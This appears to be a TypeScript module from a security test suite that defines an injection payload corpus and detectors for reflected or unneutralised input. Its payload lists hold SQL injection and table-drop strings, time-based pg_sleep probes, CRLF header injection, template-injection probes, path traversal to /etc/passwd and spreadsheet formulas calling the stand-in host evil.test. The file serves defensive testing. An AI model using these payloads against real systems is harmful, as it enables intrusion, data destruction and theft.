/**
 * Injection payload corpus for t09 security probing.
 *
 * Classes map to the track plan: SQL, NoSQL operators, header CRLF, SSTI
 * templates, CSV/formula, path traversal, oversized strings and unicode.
 * The corpus is declared in TypeScript (not `payloads/*.txt`) so the unit
 * tests type-check it and each payload carries a stable id used in case ids;
 * this is the documented deviation from the plan's file layout.
 *
 * Nothing here executes a payload: it only supplies strings and the pure
 * predicates (`isReflected`, `looksLikeFormula`) the live suites use to judge
 * a response.
 */
export type InjectionClass =
  | 'sql'
  | 'sql-sleep'
  | 'nosql'
  | 'header'
  | 'template'
  | 'csv-formula'
  | 'path-traversal'
  | 'oversized'
  | 'unicode';

export interface Payload {
  id: string;
  cls: InjectionClass;
  value: string;
  /** For sql-sleep: seconds the payload asks the DB to sleep. */
  sleepSeconds?: number;
  /** A marker that must never be reflected unescaped / evaluated. */
  marker?: string;
}

/** A unique, greppable marker so reflection is unambiguous in a response body. */
export const REFLECT_MARKER = 'AITT09XSS';

const sql: Payload[] = [
  { id: 'sql-or-1-1', cls: 'sql', value: "' OR 1=1--" },
  { id: 'sql-union', cls: 'sql', value: "' UNION SELECT NULL--" },
  { id: 'sql-drop', cls: 'sql', value: "'; DROP TABLE students;--" },
  { id: 'sql-quote', cls: 'sql', value: "1' OR '1'='1" },
  { id: 'sql-comment', cls: 'sql', value: 'admin"--' },
];

/**
 * Time-based blind SQLi probes. The live suite measures latency; a response
 * slower than the sleep window is the signal (plan: pg_sleep latency > 2.5 s).
 */
const sqlSleep: Payload[] = [
  { id: 'sql-pgsleep', cls: 'sql-sleep', value: "';SELECT pg_sleep(3)--", sleepSeconds: 3 },
  { id: 'sql-pgsleep-or', cls: 'sql-sleep', value: "' OR pg_sleep(3)--", sleepSeconds: 3 },
];

const nosql: Payload[] = [
  { id: 'nosql-gt', cls: 'nosql', value: '{"$gt":""}' },
  { id: 'nosql-ne', cls: 'nosql', value: '{"$ne":null}' },
  { id: 'nosql-where', cls: 'nosql', value: '{"$where":"sleep(3000)"}' },
  { id: 'nosql-regex', cls: 'nosql', value: '{"$regex":".*"}' },
];

const header: Payload[] = [
  {
    id: 'crlf-setcookie',
    cls: 'header',
    value: `x\r\nSet-Cookie: ${REFLECT_MARKER}=1`,
    marker: `${REFLECT_MARKER}=1`,
  },
  {
    id: 'crlf-inject-header',
    cls: 'header',
    value: `x\r\nX-Injected: ${REFLECT_MARKER}`,
    marker: `x-injected`,
  },
  { id: 'crlf-newline', cls: 'header', value: `x\nLocation: //evil.test` },
];

const template: Payload[] = [
  { id: 'tpl-jinja', cls: 'template', value: '{{7*7}}', marker: '49' },
  { id: 'tpl-es6', cls: 'template', value: '${7*7}', marker: '49' },
  { id: 'tpl-freemarker', cls: 'template', value: '<#assign x=7*7>${x}', marker: '49' },
  { id: 'tpl-angular', cls: 'template', value: '{{constructor.constructor("return 1")()}}' },
];

/**
 * CSV / spreadsheet formula injection: a field that begins with = + - @ or a
 * tab/CR is a live formula in Excel/Sheets. A safe export must neutralise it
 * (prefix a quote, or reject). `looksLikeFormula` is the detector.
 */
const csvFormula: Payload[] = [
  { id: 'csv-hyperlink', cls: 'csv-formula', value: '=HYPERLINK("http://evil.test","x")' },
  { id: 'csv-cmd', cls: 'csv-formula', value: '+cmd|"/c calc"!A1' },
  { id: 'csv-sum', cls: 'csv-formula', value: '@SUM(1+1)' },
  { id: 'csv-minus', cls: 'csv-formula', value: '-2+3' },
  { id: 'csv-webservice', cls: 'csv-formula', value: '=WEBSERVICE("http://evil.test")' },
];

const pathTraversal: Payload[] = [
  { id: 'path-etc-passwd', cls: 'path-traversal', value: '../../../../etc/passwd' },
  { id: 'path-win', cls: 'path-traversal', value: '..\\..\\..\\windows\\win.ini' },
  { id: 'path-enc', cls: 'path-traversal', value: '%2e%2e%2f%2e%2e%2fetc%2fpasswd' },
  { id: 'path-nullbyte', cls: 'path-traversal', value: '../../etc/passwd\u0000.png' },
];

const oversized: Payload[] = [
  { id: 'oversized-64k', cls: 'oversized', value: 'A'.repeat(64 * 1024) },
  { id: 'oversized-1m', cls: 'oversized', value: 'A'.repeat(1024 * 1024) },
];

const unicode: Payload[] = [
  { id: 'unicode-rtl', cls: 'unicode', value: 'admin\u202Egnp.exe' },
  { id: 'unicode-null', cls: 'unicode', value: 'a\u0000b' },
  { id: 'unicode-homoglyph', cls: 'unicode', value: '\uFF41\uFF44\uFF4D\uFF49\uFF4E' },
  { id: 'unicode-overlong', cls: 'unicode', value: '\uFEFF\u200B\u2028\u2029' },
];

export const PAYLOADS_BY_CLASS: Record<InjectionClass, Payload[]> = {
  sql,
  'sql-sleep': sqlSleep,
  nosql,
  header,
  template,
  'csv-formula': csvFormula,
  'path-traversal': pathTraversal,
  oversized,
  unicode,
};

export const INJECTION_CLASSES = Object.keys(PAYLOADS_BY_CLASS) as InjectionClass[];

export function payloadsFor(cls: InjectionClass): readonly Payload[] {
  return PAYLOADS_BY_CLASS[cls];
}

export function allPayloads(): readonly Payload[] {
  return INJECTION_CLASSES.flatMap((c) => PAYLOADS_BY_CLASS[c]);
}

/**
 * Body/field-safe payloads (no megabyte strings, no raw CRLF that fetch
 * refuses in a header). Used for JSON body and query-string probing.
 */
export function bodyPayloads(): readonly Payload[] {
  return allPayloads().filter((p) => p.cls !== 'oversized' || p.value.length <= 64 * 1024);
}

/** True when the response body contains the payload (or its marker) unescaped. */
export function isReflected(body: string, p: Payload): boolean {
  if (!body) return false;
  const needle = p.marker ?? p.value;
  // A reflected 49 for {{7*7}} only counts as SSTI if the raw template is gone.
  if (p.cls === 'template' && p.marker === '49') {
    return body.includes('49') && !body.includes(p.value);
  }
  return body.includes(needle);
}

/**
 * A spreadsheet treats a cell as a formula when it starts with = + - @ or a
 * leading tab/CR. A neutralised cell is prefixed with a quote/space or wrapped
 * so the first visible char is not one of these.
 */
export function looksLikeFormula(cell: string): boolean {
  return /^[=+\-@\t\r]/.test(cell);
}

/** Splits a single CSV line into fields, honouring RFC 4180 quoting. */
export function splitCsvLine(line: string): string[] {
  const out: string[] = [];
  let cur = '';
  let inQuotes = false;
  for (let i = 0; i < line.length; i++) {
    const ch = line[i]!;
    if (inQuotes) {
      if (ch === '"') {
        if (line[i + 1] === '"') {
          cur += '"';
          i++;
        } else inQuotes = false;
      } else cur += ch;
    } else if (ch === '"') inQuotes = true;
    else if (ch === ',') {
      out.push(cur);
      cur = '';
    } else cur += ch;
  }
  out.push(cur);
  return out;
}

/**
 * Returns the raw (unquoted) cell values of a CSV text whose unquoted form
 * begins with a formula lead character — i.e. cells that would execute. A safe
 * exporter neutralises these before quoting.
 */
export function unsafeFormulaCells(csv: string): string[] {
  const hits: string[] = [];
  for (const line of csv.split(/\r?\n/)) {
    if (!line) continue;
    for (const field of splitCsvLine(line)) {
      if (looksLikeFormula(field)) hits.push(field);
    }
  }
  return hits;
}
